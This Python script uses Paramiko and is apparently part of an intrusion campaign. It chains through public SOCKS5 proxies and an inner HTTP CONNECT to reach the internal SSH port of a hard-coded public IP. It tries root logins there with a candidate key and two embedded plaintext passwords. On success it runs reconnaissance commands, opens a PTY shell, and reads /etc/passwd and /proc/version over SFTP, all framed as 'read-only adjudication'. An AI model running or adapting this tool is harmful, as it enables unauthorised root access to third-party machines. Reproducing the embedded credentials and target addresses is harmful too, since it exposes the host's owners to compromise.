#!/usr/bin/env python3
"""Intent 9116: real SSH login adjudication through 124.64.9.117:8888
nested SOCKS5 path to 127.0.0.1:22.

Read-only only: no target writes, one command exec, PTY shell, SFTP list/read.
Uses Paramiko so the SSH identification exchange is not corrupted by a
ProxyCommand that injected a synthetic banner.
"""
import hashlib
import json
import socket
import struct
import sys
import threading
import time
import traceback
from hashlib import sha1
from pathlib import Path

import paramiko
from cryptography.hazmat.primitives import hashes
from paramiko.channel import Channel
from paramiko.common import cMSG_CHANNEL_OPEN, cMSG_CHANNEL_REQUEST
from paramiko.kex_group14 import KexGroup14SHA256
from paramiko.message import Message
from paramiko.rsakey import RSAKey
from paramiko.transport import Transport

HERE = Path(__file__).resolve().parent
TARGET = ("124.64.9.117", 8888)
PROXIES = ["8.130.90.177:999", "47.91.29.151:8585",
           "47.116.126.57:1080", "139.224.195.153:8000"]
LOCAL_VERSION = "SSH-2.0-OpenSSH_10.2p1 Ubuntu-2ubuntu3.8"
NONCE = "I9116_" + str(int(time.time()))

# Paramiko 5.x drops the legacy algorithms this replay endpoint advertises.
if "ssh-rsa" not in Transport._key_info:
    Transport._key_info = dict(Transport._key_info)
    Transport._key_info["ssh-rsa"] = RSAKey
if "ssh-rsa" not in RSAKey.HASHES:
    RSAKey.HASHES = dict(RSAKey.HASHES)
    RSAKey.HASHES["ssh-rsa"] = hashes.SHA1


class KexGroup14SHA1(KexGroup14SHA256):
    name = "diffie-hellman-group14-sha1"
    hash_algo = sha1


if "diffie-hellman-group14-sha1" not in Transport._kex_info:
    Transport._kex_info = dict(Transport._kex_info)
    Transport._kex_info["diffie-hellman-group14-sha1"] = KexGroup14SHA1


class BufferedSocket:
    def __init__(self, sock, initial=b""):
        self.sock = sock
        self.initial = initial

    def recv(self, *args, **kwargs):
        if self.initial:
            n = args[0] if args else kwargs.get("bufsize", 4096)
            data, self.initial = self.initial[:n], self.initial[n:]
            return data
        return self.sock.recv(*args, **kwargs)

    def __getattr__(self, name):
        return getattr(self.sock, name)


class PreloadedSocket(BufferedSocket):
    """Socket whose server banner was already read and whose client banner
    was already sent by read_banner(); suppress Paramiko's duplicate banner."""
    def __init__(self, sock, banner):
        super().__init__(sock, banner)
        self.suppress_banner = True

    def sendall(self, data, *args, **kwargs):
        if self.suppress_banner and data.startswith(b"SSH-2.0-"):
            self.suppress_banner = False
            return None
        return self.sock.sendall(data, *args, **kwargs)


def rx(sock, n, timeout=10):
    sock.settimeout(timeout)
    data = b""
    while len(data) < n:
        chunk = sock.recv(n - len(data))
        if not chunk:
            raise EOFError("short SOCKS5 reply")
        data += chunk
    return data


def nested_connect(proxy, timeout=10):
    host, port = proxy.rsplit(":", 1)
    sock = socket.create_connection((host, int(port)), timeout=timeout)
    sock.sendall(b"\x05\x01\x00")
    if rx(sock, 2, timeout) != b"\x05\x00":
        raise RuntimeError("SOCKS5 greeting failed")
    sock.sendall(b"\x05\x01\x00\x01" + socket.inet_aton(TARGET[0]) + struct.pack("!H", TARGET[1]))
    head = rx(sock, 4, timeout)
    if head[3] == 1:
        rx(sock, 6, timeout)
    elif head[3] == 3:
        n = rx(sock, 1, timeout)[0]
        rx(sock, n + 2, timeout)
    elif head[3] == 4:
        rx(sock, 18, timeout)
    if head[1] != 0:
        raise RuntimeError(f"SOCKS5 reply {head[1]}")
    sock.sendall(b"CONNECT 127.0.0.1:22 HTTP/1.1\r\nHost: 127.0.0.1:22\r\nProxy-Connection: keep-alive\r\n\r\n")
    sock.settimeout(timeout)
    data = b""
    while b"\r\n\r\n" not in data and len(data) < 65536:
        chunk = sock.recv(4096)
        if not chunk:
            raise EOFError("EOF before inner CONNECT headers")
        data += chunk
    head, rest = data.split(b"\r\n\r\n", 1)
    first = head.split(b"\r\n", 1)[0].decode("latin1", "replace")
    if not first.startswith("HTTP/") or " 200 " not in first:
        sock.close()
        raise OSError("inner CONNECT rejected " + first)
    return sock, rest, first


def read_banner(sock, initial=b"", timeout=8):
    # Send our identification; some listeners wait for the client banner.
    sock.sendall((LOCAL_VERSION + "\r\n").encode())
    data = initial
    end = time.monotonic() + timeout
    while b"\n" not in data and time.monotonic() < end:
        sock.settimeout(max(0.05, end - time.monotonic()))
        try:
            chunk = sock.recv(4096)
        except (socket.timeout, TimeoutError):
            break
        if not chunk:
            break
        data += chunk
    if b"SSH-" not in data:
        raise RuntimeError("no SSH banner: " + repr(data[:300]))
    return data


def has_remote_key(transport):
    try:
        return transport.get_remote_server_key() is not None
    except paramiko.SSHException:
        return False


def open_transport(proxy):
    sock, rest, inner = nested_connect(proxy)
    banner = read_banner(sock, rest)
    transport = Transport(PreloadedSocket(sock, banner))
    transport.banner_timeout = 10
    transport.handshake_timeout = 20
    transport.auth_timeout = 12
    security = transport.get_security_options()
    security.kex = ("diffie-hellman-group14-sha1", "diffie-hellman-group14-sha256",
                    "curve25519-sha256@libssh.org", "ecdh-sha2-nistp256",
                    "diffie-hellman-group-exchange-sha256")
    security.key_types = ("ssh-rsa", "ssh-ed25519", "ecdsa-sha2-nistp256")
    security.ciphers = ("aes256-cbc", "aes128-cbc", "aes256-ctr", "aes128-ctr")
    security.digests = ("hmac-sha1", "hmac-sha2-256")
    security.compression = ("none",)
    completion = threading.Event()
    transport.start_client(event=completion, timeout=20)
    end = time.monotonic() + 20
    while time.monotonic() < end:
        if has_remote_key(transport) and transport.local_cipher:
            break
        if not transport.is_active():
            raise RuntimeError("SSH negotiation stopped: " + repr(transport.get_exception()))
        time.sleep(0.05)
    else:
        raise TimeoutError("SSH negotiation did not complete")
    info = {
        "inner_connect": inner,
        "server_banner": banner.split(b"\n", 1)[0].decode("latin1", "replace"),
        "remote_version": transport.remote_version,
        "host_key_type": transport.host_key_type,
        "host_key_sha256": hashlib.sha256(transport.get_remote_server_key().asbytes()).hexdigest(),
        "cipher": transport.local_cipher,
        "mac": transport.local_mac,
    }
    return sock, transport, info


def open_channel(transport):
    transport.lock.acquire()
    try:
        chanid = transport._next_channel()
        window = transport._sanitize_window_size(131072)
        packet = transport._sanitize_packet_size(32768)
        opening = Message()
        opening.add_byte(cMSG_CHANNEL_OPEN)
        opening.add_string("session")
        opening.add_int(chanid)
        opening.add_int(window)
        opening.add_int(packet)
        channel = Channel(chanid)
        transport._channels.put(chanid, channel)
        transport.channel_events[chanid] = threading.Event()
        transport.channels_seen[chanid] = True
        channel._set_transport(transport)
        channel._set_window(window, packet)
        event = transport.channel_events[chanid]
    finally:
        transport.lock.release()
    transport._send_user_message(opening)
    return channel, chanid, event


def send_request(transport, chanid, kind, *values):
    request = Message()
    request.add_byte(cMSG_CHANNEL_REQUEST)
    request.add_int(chanid)
    request.add_string(kind)
    request.add_boolean(True)
    for value in values:
        if isinstance(value, bool):
            request.add_boolean(value)
        elif isinstance(value, int):
            request.add_int(value)
        else:
            request.add_string(value)
    transport._send_user_message(request)


def drain_channel(channel, timeout=10):
    channel.settimeout(0.5)
    out, err = [], []
    end = time.monotonic() + timeout
    while time.monotonic() < end:
        for target, getter in ((out, channel.recv), (err, channel.recv_stderr)):
            try:
                data = getter(65535)
            except (socket.timeout, TimeoutError):
                data = b""
            except (EOFError, OSError):
                data = b""
            if data:
                target.append(data)
    rc = None
    if channel.exit_status_ready:
        try:
            rc = channel.recv_exit_status()
        except Exception:
            rc = None
    return b"".join(out).decode("utf-8", "replace"), b"".join(err).decode("utf-8", "replace"), rc


def auth_key(transport, key):
    transport.auth_publickey("root", paramiko.PKey.from_path(str(key)))
    return bool(transport.is_authenticated())


def auth_password(transport, password):
    transport.auth_password("root", password)
    return bool(transport.is_authenticated())


def run_case(proxy, case, key_path=None, password=None, attempts=3):
    rows = []
    for attempt in range(attempts):
        row = {"kind": "ssh", "case": case, "proxy": proxy, "nonce": NONCE,
               "attempt": attempt, "authenticated": False, "real_login": False}
        if key_path is not None:
            row["key"] = key_path.name
        if password is not None:
            row["password_label"] = password
        sock = transport = None
        try:
            sock, transport, info = open_transport(proxy)
            row.update(info)
            if key_path is not None:
                row["authenticated"] = auth_key(transport, key_path)
            else:
                row["authenticated"] = auth_password(transport, password)
            if case == "wrong_key":
                row["unexpected_acceptance"] = bool(row["authenticated"])
                row["wrong_key_rejected"] = not row["authenticated"]
            elif row["authenticated"]:
                if case in ("exec", "password_exec"):
                    command = (
                        f"echo {NONCE}_BEGIN; echo ID_BEGIN; id; echo ID_END; "
                        f"echo WHOAMI_BEGIN; whoami; echo WHOAMI_END; "
                        f"echo HOSTNAME_BEGIN; hostname; echo HOSTNAME_END; "
                        f"echo PWD_BEGIN; pwd; echo PWD_END; "
                        f"echo READONLY_BEGIN; ls -la /root/.ssh 2>/dev/null; "
                        f"ls -la /root 2>/dev/null; cat /etc/hostname 2>/dev/null; "
                        f"echo {NONCE}_RC=37; exit 37")
                    channel, chanid, event = open_channel(transport)
                    send_request(transport, chanid, "exec", command)
                    event.wait(3)
                    row["channel_open_event"] = bool(event.is_set())
                    out, err, rc = drain_channel(channel, timeout=10)
                    row.update({"stdout": out[:8000], "stderr": err[:2000],
                                "command_rc": rc,
                                "whoami_output": out.split("WHOAMI_BEGIN\r\n", 1)[-1].split("WHOAMI_END", 1)[0].strip() if "WHOAMI_BEGIN\r\n" in out else "",
                                "hostname_output": out.split("HOSTNAME_BEGIN\r\n", 1)[-1].split("HOSTNAME_END", 1)[0].strip() if "HOSTNAME_BEGIN\r\n" in out else ""})
                    row["unique_markers"] = (NONCE + "_BEGIN" in out and NONCE + "_RC=37" in out)
                    row["real_login"] = bool(
                        row["authenticated"] and row["unique_markers"] and rc == 37
                        and "uid=" in out and row["whoami_output"] and row["hostname_output"])
                    if "READONLY_BEGIN" in out:
                        row["read_only_material"] = True
                elif case == "pty":
                    channel, chanid, event = open_channel(transport)
                    send_request(transport, chanid, "pty-req", "xterm", 80, 24, 0, 0, b"")
                    send_request(transport, chanid, "shell")
                    event.wait(3)
                    row["channel_open_event"] = bool(event.is_set())
                    time.sleep(0.4)
                    commands = (
                        f"echo {NONCE}_PTY_BEGIN; id; echo PTY_WHOAMI_BEGIN; whoami; echo PTY_WHOAMI_END; "
                        f"echo PTY_HOSTNAME_BEGIN; hostname; echo PTY_HOSTNAME_END; "
                        f"echo PTY_PWD_BEGIN; pwd; echo PTY_PWD_END; "
                        f"echo {NONCE}_PTY_RC=23; exit 23\n")
                    try:
                        channel.send(commands)
                        row["pty_input_sent"] = True
                    except Exception as exc:
                        row["pty_input_error"] = f"{type(exc).__name__}: {exc}"
                    out, err, rc = drain_channel(channel, timeout=10)
                    row.update({"stdout": out[:8000], "stderr": err[:2000],
                                "command_rc": rc,
                                "pty_echo": commands.split(";")[0] in out})
                    row["unique_markers"] = (NONCE + "_PTY_BEGIN" in out and NONCE + "_PTY_RC=23" in out)
                    row["real_login"] = bool(
                        row["authenticated"] and row["unique_markers"] and rc == 23 and "uid=" in out)
                elif case == "sftp":
                    channel, chanid, event = open_channel(transport)
                    send_request(transport, chanid, "subsystem", "sftp")
                    event.wait(3)
                    row["channel_open_event"] = bool(event.is_set())
                    time.sleep(0.3)
                    sftp = paramiko.SFTPClient(channel)
                    row["sftp_server_version"] = getattr(sftp, "server_version", None)
                    try:
                        entries = sftp.listdir_attr("/")
                        row["root_entries"] = [e.filename for e in entries[:40]]
                    except Exception as exc:
                        row["list_error"] = f"{type(exc).__name__}: {exc}"
                    files = {}
                    for path in ("/etc/hostname", "/etc/passwd", "/proc/version"):
                        try:
                            with sftp.open(path, "rb") as handle:
                                data = handle.read(4096)
                            files[path] = data.decode("utf-8", "replace")[:400]
                        except Exception as exc:
                            files[path] = f"ERROR {type(exc).__name__}: {exc}"
                    row["files"] = files
                    row["read_only_material"] = any(
                        not str(v).startswith("ERROR") and str(v).strip() for v in files.values())
                    row["real_login"] = bool(row["authenticated"] and row.get("root_entries") and row["read_only_material"])
                    try:
                        sftp.close()
                    except Exception:
                        pass
            else:
                row["error"] = "authentication returned without success"
            rows.append(row)
            if case == "wrong_key" and not row["authenticated"]:
                break
            if row["real_login"]:
                break
        except Exception as exc:
            row["error"] = f"{type(exc).__name__}: {exc}"
            row["traceback"] = traceback.format_exc(limit=3)
            if transport is not None:
                row["transport_authenticated"] = bool(transport.is_authenticated())
                row["transport_exception"] = repr(transport.get_exception())
            rows.append(row)
        finally:
            if transport is not None:
                try:
                    transport.close()
                except Exception:
                    pass
            elif sock is not None:
                try:
                    sock.close()
                except Exception:
                    pass
        time.sleep(1)
    return rows


def emit(row):
    print(json.dumps(row, ensure_ascii=False), flush=True)


def main():
    keys = json.loads((HERE / "probe_keys.json").read_text()) if (HERE / "probe_keys.json").exists() else {}
    key_dir = HERE / "probe_key_files"
    key_dir.mkdir(exist_ok=True)
    key_paths = {}
    for name, text in keys.items():
        path = key_dir / name
        path.write_text(text)
        path.chmod(0o600)
        key_paths[name] = path
    print(json.dumps({"start": NONCE, "proxies": PROXIES, "inner": "127.0.0.1:22", "keys": list(key_paths)}), flush=True)
    rows = []
    for proxy in PROXIES:
        # 1) negative control: an arbitrary generated key must be rejected.
        if "i9068_wrong_ed25519" in key_paths:
            for row in run_case(proxy, "wrong_key", key_paths["i9068_wrong_ed25519"]):
                rows.append(row); emit(row)
        # 2) control key: nonce exec / PTY / read-only SFTP.
        if "i9068_control_ed25519" in key_paths:
            for case in ("exec", "pty", "sftp"):
                for row in run_case(proxy, case, key_paths["i9068_control_ed25519"]):
                    rows.append(row); emit(row)
        # 3) existing candidate key and known plaintext passwords (read-only).
        if "art253_rsa" in key_paths:
            for row in run_case(proxy, "existing", key_paths["art253_rsa"]):
                rows.append(row); emit(row)
        for password in ("Mon07071988", "csYSHEPEumCyswx1"):
            for row in run_case(proxy, "password_exec", password=password):
                rows.append(row); emit(row)
    summary = {
        "nonce": NONCE,
        "attempts": len(rows),
        "wrong_key_rejected": sum(bool(r.get("wrong_key_rejected")) for r in rows),
        "wrong_key_accepted": sum(bool(r.get("unexpected_acceptance")) for r in rows),
        "authenticated_count": sum(bool(r.get("authenticated")) for r in rows),
        "real_login_count": sum(bool(r.get("real_login")) for r in rows),
        "unique_command_output_count": sum(bool(r.get("unique_markers")) for r in rows),
        "read_only_material_count": sum(bool(r.get("read_only_material")) for r in rows),
    }
    (HERE / "ssh_probe_9116_summary.json").write_text(json.dumps(summary, ensure_ascii=False, indent=2), encoding="utf-8")
    print("SUMMARY " + json.dumps(summary, ensure_ascii=False), flush=True)


if __name__ == "__main__":
    main()
